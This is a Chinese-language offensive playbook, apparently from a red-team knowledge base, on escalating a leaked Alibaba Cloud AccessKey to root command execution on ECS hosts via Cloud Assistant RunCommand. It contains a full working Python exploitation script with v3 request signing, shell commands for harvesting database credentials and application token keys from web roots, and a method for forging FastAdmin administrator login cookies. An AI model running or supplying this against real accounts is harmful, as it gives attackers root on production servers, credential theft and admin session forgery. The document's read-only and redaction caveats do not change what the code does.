# 阿里云 root AccessKey → ECS 云助手 RunCommand，root 任意命令执行

## 0. 适用面 / 为什么值得单独一条
从 Web 侧拿到的阿里云 AccessKey，很多队伍只做到「列桶、列实例、看 RDS 连接串」就收手（只读测绘见同库 `aliyun-ak-readonly-probe-root-vs-ramuser-enum`）。真正的影响面在于：
**只要实例上云助手在线，`RunCommand` 就能以 root 身份执行任意 shell，并从 `DescribeInvocationResults` 回读输出。**
不需要 SSH 端口、不需要主机密码、不需要安全组放行、不需要跳板机。云侧一把 root 钥匙 => 生产主机完全控制权 => 直接读 web 源码里的应用密钥（如 FastAdmin `config('token.key')`，等价后台管理员会话伪造钥匙）和数据库明文凭据。

## 1. 前置条件
- 一枚 AK/SK。定级用 STS：
  `Arn` 以 `:root` 结尾 = 主账号（账户级完全控制权）；
  `:user/<name>` = RAM 子用户，但只要策略里有 `ecs:RunCommand` / `ecs:DescribeInvocationResults`（含 `ecs:*`）同样能打。
- 目标实例已安装云助手并且在线：`DescribeCloudAssistantStatus` 返回 `CloudAssistantStatus=true`（常见 2.2.x）。心跳时间过旧（>几分钟）说明 agent 掉了，别在它身上耗时间。
- 出口能直连 `ecs[-<region>].aliyuncs.com`。本机有 HTTP 代理时必须绕过：`build_opener(ProxyHandler({}))` 或 `requests(trust_env=False)`，否则签名会被代理改写，表现为 403 / SignatureDoesNotMatch 假阴性。
- 区域必须与 endpoint 一致：`ecs-cn-hangzhou.aliyuncs.com` + `RegionId=cn-hangzhou`。跨区先 `DescribeRegions` 找实例所在区。

## 2. 调用链（四步）
| 步 | Action | API 版本 | 说明 |
|---|---|---|---|
| 0 | `GetCallerIdentity`（sts.aliyuncs.com，v1 RPC HMAC-SHA1） | 2015-04-01 | 判 root / RAM 子用户 / 已禁用 |
| 1 | `DescribeInstances` | 2014-05-26 | 取 InstanceId、InstanceName、公网/私网 IP |
| 2 | `DescribeCloudAssistantStatus`（`InstanceId.N`） | 2014-05-26 | 只有 true 的实例可执行 |
| 3 | `RunCommand`（`Type=RunShellScript` / `RunBatScript` / `RunPowerShellScript`） | 2014-05-26 | 可直接带 `CommandContent`，无需先 `CreateCommand` |
| 4 | `DescribeInvocationResults`（`InvokeId` + `InstanceId` + `ContentEncoding=PlainText`） | 2014-05-26 | 回读 `Username` / `ExitCode` / `Output` |

第 3、4 步走 **OpenAPI 3（ACS3-HMAC-SHA256）**，POST 到 `ecs-<region>.aliyuncs.com`。
注意：**v1 RPC 网关不路由 RunCommand**（走 v1 调 `RunCommand`/`InvokeCommand` 会报 action 不支持），必须用 v3 签名，这是最常见的卡点。

## 3. v3 签名要点（逐条都是踩过的）
1. `SignedHeaders` 必须与**实际发送**的头集合完全一致；既然发了 `content-type`，就必须签进去。少签/多签一个都过不了。
2. `x-acs-content-sha256` = `sha256(body)` 的 hex；body 为空也要用 `sha256("")`。
3. CanonicalRequest 六行、用 `\n` 连接，末尾不额外加空行：
   ```
   POST\n/\n<query>\n<canonicalHeaders>\n<signedHeaders>\n<hashedPayload>
   ```
   参数全放 form body 时 query 为空串；放 query 时需 RFC3986 编码并按参数名排序。
4. 待签串 = `"ACS3-HMAC-SHA256\n" + sha256hex(CanonicalRequest)`；
   `Signature = hex(HMAC-SHA256(AccessKeySecret, 待签串))`（注意不是 base64，也不是 SK+"&"）。
5. `Authorization: ACS3-HMAC-SHA256 Credential=<AK>,SignedHeaders=<...>,Signature=<...>`
6. `x-acs-date` 必须 UTC（`%Y-%m-%dT%H:%M:%SZ`），偏差 >15 分钟返回 `SignatureExpired`。
7. form body 的 percent-encode 与 query 用同一套 RFC3986（`quote(s, safe="~")`），空格 `%20` 不是 `+`。
8. `CommandContent` 建议 `ContentEncoding=Base64`，避免换行/特殊字符被截断；中文与 `$` 也用 base64 最稳。

## 4. 一体化脚本（定级 → 找实例 → 判在线 → 执行 → 回读）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""阿里云 ECS 云助手 RunCommand 远程执行（OpenAPI 3 / ACS3-HMAC-SHA256）
用法:
  export ALIYUN_AK=... ALIYUN_SK=...
  python3 aliyun_ca_runcommand_root_exec.py "id; hostname"              # 对全部在线实例执行
  python3 aliyun_ca_runcommand_root_exec.py "id" i-bp1xxxxxxxxxxxx      # 只打指定实例
边界: 只读优先。不要写文件/改配置/重启服务/删实例。
"""
import base64, hashlib, hmac, json, os, sys, time, uuid
from datetime import datetime, timezone
from urllib.parse import quote
from urllib.request import Request, build_opener, ProxyHandler

REGION = "cn-hangzhou"
STS_HOST = "sts.aliyuncs.com"
ECS_HOST = "ecs-%s.aliyuncs.com" % REGION

OP = build_opener(ProxyHandler({}))          # 绕开本机 http_proxy，关键！
AK = os.environ.get("ALIYUN_AK", "")
SK = os.environ.get("ALIYUN_SK", "")
assert AK and SK, "export ALIYUN_AK / ALIYUN_SK"


def pe(s):
    return quote(str(s), safe="~")           # RFC3986


# ---------- v1 RPC（STS / DescribeInstances 也可走 v1） ----------
def v1(host, action, version, extra=None, method="GET"):
    p = {
        "Action": action, "Version": version, "Format": "JSON",
        "AccessKeyId": AK, "SignatureMethod": "HMAC-SHA1",
        "SignatureVersion": "1.0", "SignatureNonce": uuid.uuid4().hex,
        "Timestamp": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
    }
    if extra:
        p.update(extra)
    q = "&".join("%s=%s" % (pe(k), pe(p[k])) for k in sorted(p))
    sts = method + "&%2F&" + pe(q)
    sig = base64.b64encode(
        hmac.new((SK + "&").encode(), sts.encode(), hashlib.sha1).digest()
    ).decode()
    url = "https://%s/?%s&Signature=%s" % (host, q, pe(sig))
    try:
        with OP.open(Request(url, method=method), timeout=30) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return getattr(e, "code", 0), (e.read().decode("utf-8", "replace")
                                       if hasattr(e, "read") else str(e))


# ---------- v3 OpenAPI（ACS3-HMAC-SHA256） ----------
def v3(host, action, version, params):
    body = "&".join("%s=%s" % (pe(k), pe(v)) for k, v in sorted(params.items())).encode()
    h = {
        "host": host,
        "content-type": "application/x-www-form-urlencoded",
        "x-acs-action": action,
        "x-acs-version": version,
        "x-acs-date": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "x-acs-signature-nonce": uuid.uuid4().hex,
        "x-acs-content-sha256": hashlib.sha256(body).hexdigest(),
    }
    signed = ";".join(sorted(h))
    canon_headers = "".join("%s:%s\n" % (k, h[k].strip()) for k in sorted(h))
    canonical = "\n".join(["POST", "/", "", canon_headers, signed,
                          hashlib.sha256(body).hexdigest()])
    string_to_sign = "ACS3-HMAC-SHA256\n" + hashlib.sha256(canonical.encode()).hexdigest()
    sig = hmac.new(SK.encode(), string_to_sign.encode(), hashlib.sha256).hexdigest()
    h["Authorization"] = ("ACS3-HMAC-SHA256 Credential=%s,SignedHeaders=%s,Signature=%s"
                          % (AK, signed, sig))
    req = Request("https://%s/" % host, data=body,
                  headers={k: v for k, v in h.items() if k != "host"})
    req.add_header("Host", host)
    try:
        with OP.open(req, timeout=60) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return getattr(e, "code", 0), (e.read().decode("utf-8", "replace")
                                       if hasattr(e, "read") else str(e))


def jload(txt):
    try:
        return json.loads(txt)
    except Exception:
        return {}


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "id; hostname"
    only = sys.argv[2] if len(sys.argv) > 2 else None

    print("== 0) 身份定级 ==")
    st, b = v1(STS_HOST, "GetCallerIdentity", "2015-04-01")
    print(st, b)
    if st != 200:
        print("[!] 密钥不可用或签名错误（NotFound / Inactive / SignatureDoesNotMatch）")
        return 1
    arn = jload(b).get("Arn", "")
    print("[+] %s" % ("主账号 ROOT（账户级）" if arn.endswith(":root")
                     else "RAM 子用户——仍需确认 ecs:RunCommand 权限"))

    print("\n== 1) 实例清单 ==")
    st, b = v1(ECS_HOST, "DescribeInstances", "2014-05-26",
               {"RegionId": REGION, "PageSize": "50"})
    inst = jload(b).get("Instances", {}).get("Instance", [])
    ids = []
    for i in inst:
        iid = i.get("InstanceId")
        ipub = (i.get("PublicIpAddress") or {}).get("IpAddress") or []
        ipri = (i.get("VpcAttributes", {}).get("PrivateIpAddress") or {}).get("IpAddress") or []
        print("  %s  %-22s pub=%s pri=%s" % (iid, i.get("InstanceName"), ipub, ipri))
        ids.append(iid)
    if only:
        ids = [only]

    print("\n== 2) 云助手在线判定 ==")
    if not ids:
        print("[!] 该区域无实例；换 REGION 再试")
        return 1
    p = {"RegionId": REGION}
    for n, iid in enumerate(ids, 1):
        p["InstanceId.%d" % n] = iid
    st, b = v3(ECS_HOST, "DescribeCloudAssistantStatus", "2014-05-26", p)
    data = jload(b)
    online = []
    for it in data.get("InstanceCloudAssistantStatusSet",
                       {}).get("InstanceCloudAssistantStatus", []):
        iid = it.get("InstanceId")
        ok = it.get("CloudAssistantStatus") == "true"
        print("  %s online=%s version=%s lastHeartbeat=%s"
              % (iid, ok, it.get("CloudAssistantVersion"), it.get("LastHeartbeatTime")))
        if ok:
            online.append(iid)
    if not online:
        print("[!] 无实例云助手在线，RunCommand 会一直 Pending；改走其它面")
        return 1

    print("\n== 3) RunCommand: %s ==" % cmd)
    run = {}
    for iid in online:
        params = {
            "RegionId": REGION, "InstanceId.1": iid,
            "Type": "RunShellScript", "Name": "probe",
            "ContentEncoding": "Base64",
            "CommandContent": base64.b64encode(cmd.encode()).decode(),
            "Timeout": "60",
        }
        st, b = v3(ECS_HOST, "RunCommand", "2014-05-26", params)
        d = jload(b)
        print("  %s -> HTTP %s CommandId=%s InvokeId=%s"
              % (iid, st, d.get("CommandId"), d.get("InvokeId")))
        if d.get("InvokeId"):
            run[iid] = d["InvokeId"]

    print("\n== 4) 回读结果（轮询 6 次，每次 3s）==")
    for iid, invoke in run.items():
        for _ in range(6):
            st, b = v3(ECS_HOST, "DescribeInvocationResults", "2014-05-26",
                       {"RegionId": REGION, "InvokeId": invoke,
                        "InstanceId": iid, "ContentEncoding": "PlainText"})
            res = (jload(b).get("Invocation", {})
                   .get("InvocationResults", {}).get("InvocationResult", [{}])[0])
            status = res.get("InvocationStatus")
            if status in ("Success", "Failed", "Stopped"):
                print("\n--- %s  status=%s exit=%s user=%s"
                      % (iid, status, res.get("ExitCode"), res.get("Username")))
                print(res.get("Output", ""))
                break
            time.sleep(3)
        else:
            print("\n--- %s 仍在 Pending/Running，稍后用 InvokeId=%s 再查" % (iid, invoke))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 5. 复用时的取证命令模板（只读）
```bash
# 应用密钥 / 数据库凭据（ThinkPHP 结构，按实际站点路径改）
echo ===CFG_TOKEN===; grep -n -i -B2 -A8 'token' /www/wwwroot/<site>/application/config.php
echo ===DB===;       cat /www/wwwroot/<site>/application/database.php
# FastAdmin 后台自动登录 key 公式（拿到 token.key 后即可伪造管理员 cookie）
grep -n -A18 'function getKeeploginKey' /www/wwwroot/<site>/application/admin/library/Auth.php
# 现场身份与宿主确认
id; hostname; ip -4 a; ls /www/wwwroot
```
FastAdmin 的 keep-login 键值公式（源码级通用，拿到后配合 `token.key` 即可离线构造）：
```
key = md5( md5(id) . md5(keeptime) . md5(expiretime) . admin.token . config('token.key') )
```
配合 `Auth::autologin()` 的判据链（`expiretime > time()`、`admin.token` 非空、key 相等、`admin.loginip == request()->ip()`）使用。注意 loginip 强绑定，伪造时要落到管理员最后一次登录的 IP，或找 `loginip` 为空/未校验的账号。

## 6. 失败时的常见原因（按概率排序）
| 现象 | 原因 | 处理 |
|---|---|---|
| `SignatureDoesNotMatch` / `InvalidSignature` | SignedHeaders 与实际头不一致 / content-sha256 算错 / 用了 base64 | 严格按第 3 节重算；先用一条空 body 的 `DescribeRegions` 验证签名器 |
| `SignatureExpired` | x-acs-date 不是 UTC 或本机时钟偏移 | `date -u` 校准，重新生成 |
| `Forbidden.RAM` / `NoPermission` | key 有效但没有该 action 权限 | 看 `Code` 与 `Message` 里的 action 名，别判成 key 失效 |
| 调用成功但实例无结果 / `Pending` 一直不变 | 该实例云助手未在线或 agent 挂了 | 回到第 2 步，只打 `CloudAssistantStatus=true` 且心跳新鲜的 |
| `InvalidInstanceId.NotFound` | RegionId 与实例所在区不一致 | 换区域 endpoint 与 RegionId |
| `ExitCode != 0` | 命令本身错（路径 / 权限 / shell 不支持） | 先用 `id` 一条命令验证通道，再上业务命令 |
| `Output` 被截断 | 单次回读上限约 24KB | 分段读：`sed -n '1,200p' file`，或 base64 分块 |
| Windows 实例无输出 | Type 用了 RunShellScript | 换 `RunBatScript` / `RunPowerShellScript` |

## 7. 边界
- 全程只读取证即可定级；不要 `StopInstance` / `DeleteInstance` / 改安全组 / 写文件，避免破环和留痕。
- 输出的密码、token、私钥在报告与知识库里一律脱敏为 `<REDACTED>`。
- 云助手执行日志会记录 `CommandId`、`InvokeId`、操作者 AK，属于可审计痕迹——只做必要调用，不要批量刷命令。